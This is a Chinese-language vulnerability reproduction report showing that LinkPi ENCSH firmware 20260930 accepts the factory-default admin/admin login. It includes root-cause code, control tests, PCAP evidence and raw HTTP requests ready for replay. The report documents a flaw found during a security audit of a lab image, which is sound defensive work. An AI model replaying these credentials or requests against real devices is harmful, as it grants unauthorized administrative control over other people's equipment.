# VULN-default-admin-creds —— LinkPi ENCSH 20260930 出厂默认管理员凭据 `admin/admin` 可直接登录管理后台（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 发现来源：本轮自审（固件 `/link/config/passwd.json`；`/link/action.php` → `Link\Ctx\Login::onLogin`）
- 漏洞组件：`/link/config/passwd.json` 出厂默认值 + `/link/webflex/link/action.php` 登录入口
- 根因：固件出厂 `passwd.json` 为
  `[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"}, ...]`，
  该 MD5 即 `md5("admin")`；登录接口只比 `md5(password)`，未要求改密，默认口令即可拿到
  `$_SESSION['login']="admin"` 的管理员会话。
- 触发：未认证 `POST /link/action.php`（`application/x-www-form-urlencoded`）
  `username=admin&password=admin` → 302 `Location: /dashboard.php` + `Set-Cookie: PHPSESSID=...`
- 可观察现象：
  - 对照 1：无会话 `GET /dashboard.php` → 302 `/login.php`
  - 对照 2：`admin` + 错误口令 `wrongpass-control` → 302 `/login.php?u=e`，其 cookie 访问 `/dashboard.php` 仍 302
  - 触发/重放：`admin/admin` 登录后 `GET /dashboard.php` → **200**（LinkPi 页面），
    `GET /sys.php`（`session.php` 保护页）→ **200**
- 证据：`evidence/VULN-default-admin-creds.pcap`（104 帧）、`poc/VULN-default-admin-creds.py`、本报告
- 估计严重度：CWE-1392（使用默认凭据）/ CWE-521，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（拿到管理员会话）
- 备注：本条目属“已知默认口令”类，风险等级取决于设备是否强制首次改密；本固件在认证层没有
  任何强制改密或首次登录拦截（登录后直接进 `/dashboard.php`，200）。

## 2. 前置条件与边界

- 需要的配置：无（出厂默认）。
- 触发条件：访问 Web 端口 80。
- 不覆盖：`superadmin` 的默认口令（hash `8136684ebace0b40094d37aecf66269f` 未破解）；
  设备首次开机初始化流程是否会在真机上提示改密（本实验室直接以出厂配置启动，未验证真机首启向导）。
- 本条目与 CVE-2026-155911/155912 无依赖：独立登录即可进入管理后台。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img` sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`
  - 镜像 `linkpi-encsh:20260930`，digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28
- 源码要点：`link/ctx/login.php` `if($data[$i]["name"]==$uname && $data[$i]["passwd"]==md5($passwd)) $_SESSION['login']=$uname;`
  与 `link/session.php` 的 `in_array($_SESSION['login'],["admin","superadmin"])` 门槛。

- ENCSH 平台差异（与 ENC1 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）。
  - 二进制：`bin/busybox`、`usr/php/sbin/php-fpm`、`usr/nginx/sbin/nginx` 及 `/link/bin/*`
    的 sha256 与 ENC1 完全相同（BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 +
    nginx-http-flv-module 1.2.4 均相同）。
  - 文件差集：ENCSH 缺 `link/bin/PTZ`、`link/impt/openFont.ttf`、`ko/extdrv/8821cu.ko`、
    `ko/extdrv/8852bu.ko`；`/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/
    `group.json`/`config.json`/`videoBuffer.json`/`edid/edid.bin`/`fac` 内容不同
    （机型 ENCSH：SDI+HDMI、4 路解码、4K30）。
  - ENCSH 固件：`rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；`rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；解包出 UBIFS 卷
    `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=302, files=1954, exec=824, links=1555）。
  - 镜像 `linkpi-encsh:20260930` digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 <image>
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-default-admin-creds.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-default-admin-creds \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 6 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php`（无 cookie） | 302 `/login.php`（对照） |
| 2 | `POST /link/action.php` `admin/wrongpass-control` | 302 `/login.php?u=e` |
| 3 | `GET /dashboard.php`（用第 2 步 cookie） | 302（对照：未认证） |
| 4 | `POST /link/action.php` `admin/admin` | 302 `/dashboard.php` + `PHPSESSID` |
| 5 | `GET /dashboard.php`（用第 4 步 cookie） | 200（LinkPi 页面） |
| 6 | `GET /sys.php`（用第 4 步 cookie） | 200（session.php 保护页） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：无会话访问 `/dashboard.php`

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-651f6f3beb56eb743e0d8f74
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=74f8e2a141ad3fe05b6cd573c2333fbd; path=/
Location: /login.php
```

### 第 2 步：对照：错误口令登录

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 41
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-651f6f3beb56eb743e0d8f74
Connection: close

username=admin&password=wrongpass-control
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=72f319f2604f52d432b0eba112f402e3; path=/
Location: /login.php?u=e
```

### 第 3 步：触发：`admin/admin` 默认口令登录（302 + `Set-Cookie: PHPSESSID=…`）

```http
POST /link/action.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 29
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/x-www-form-urlencoded
X-Repro-Nonce: RV-651f6f3beb56eb743e0d8f74
Connection: close

username=admin&password=admin
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: application/json
Set-Cookie: PHPSESSID=ffe87ecd0c7d05356bc00b29dad4d88d; path=/
Location: /dashboard.php
```

### 第 4 步：重放：带该 Cookie 请求 `/dashboard.php` → 200

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=ffe87ecd0c7d05356bc00b29dad4d88d
X-Repro-Nonce: RV-651f6f3beb56eb743e0d8f74
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
 <head>
     
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" con…
```

### 第 5 步：重放：带该 Cookie 请求 `/sys.php` → 200

```http
GET /sys.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Cookie: PHPSESSID=ffe87ecd0c7d05356bc00b29dad4d88d
X-Repro-Nonce: RV-651f6f3beb56eb743e0d8f74
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="uft-8">
<head>
    
<meta charset="utf-8">
<meta name="renderer" content="webkit"/>
<meta name="force-rendering" content="webkit"/>
<meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="google" content=…
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-default-admin-creds.pcap`
- 帧数：**104**；sha256：`4e176c16457c09e8fd15d72f1aa7c2405be310d6120a1e9f7aab1db4498bc641`
- 本次运行 nonce：`RV-651f6f3beb56eb743e0d8f74`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **6** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57172`（宿主发布端口）；时间窗 2026-12-20T01:56:49Z – 2026-12-20T01:56:49Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：6 个 HTTP 请求、6 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 18 `POST /link/action.php` → 帧 21 (**302**)
  - 帧 31 `GET /dashboard.php` → 帧 33 (**302**)
  - 帧 44 `POST /link/action.php` → 帧 47 (**302**)
  - 帧 57 `GET /dashboard.php` → 帧 69 (**200**)
  - 帧 79 `GET /sys.php` → 帧 98 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 21（stream 1）→ HTTP **302**（空 body）
- 帧 33（stream 2）→ HTTP **302**（空 body）
- 帧 47（stream 3）→ HTTP **302**（空 body）
- 帧 69（stream 4）→ HTTP **200**，body: `<!doctype html> <html lang="uft-8"> <head> <meta charset="utf-8"> <meta name="renderer" content="webkit"/> <meta name="force-rendering" content="webki…`
- 帧 98（stream 5）→ HTTP **200**，body: `<!doctype html> <html lang="uft-8"> <head> <meta charset="utf-8"> <meta name="renderer" content="webkit"/> <meta name="force-rendering" content="webki…`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS admin/admin session -> /dashboard.php 200, /sys.php 200`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 无会话 `/dashboard.php` | 302 `/login.php` | 302 |
| 对照 2 | admin + 错误口令 | 302 `/login.php?u=e`，cookie 无效 | 302，随后 `/dashboard.php` 仍 302 |
| 触发 | admin/admin | 302 `/dashboard.php` + session | 302 + `PHPSESSID` |
| 重放 | 带会话 `/dashboard.php`、`/sys.php` | 200 | 200、200 |

## 7. 没测 / 未成功的部分（如实边界）

- 未破解 `superadmin` 默认哈希；未验证真机首启时是否强制改密（实验室为出厂配置直接启动）。
- 该条目属默认凭据类（可能与厂商已知默认值重叠），严重度按拿到管理员会话估算；
  如果厂商文档要求首次登录改密，则实际风险降低。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发模型）。

## 8. 参考

- 固件 `/link/config/passwd.json`、`/link/webflex/link/ctx/login.php`、`/link/webflex/link/action.php`、
  `/link/webflex/link/session.php`（20260930 rootfs 原始文件）
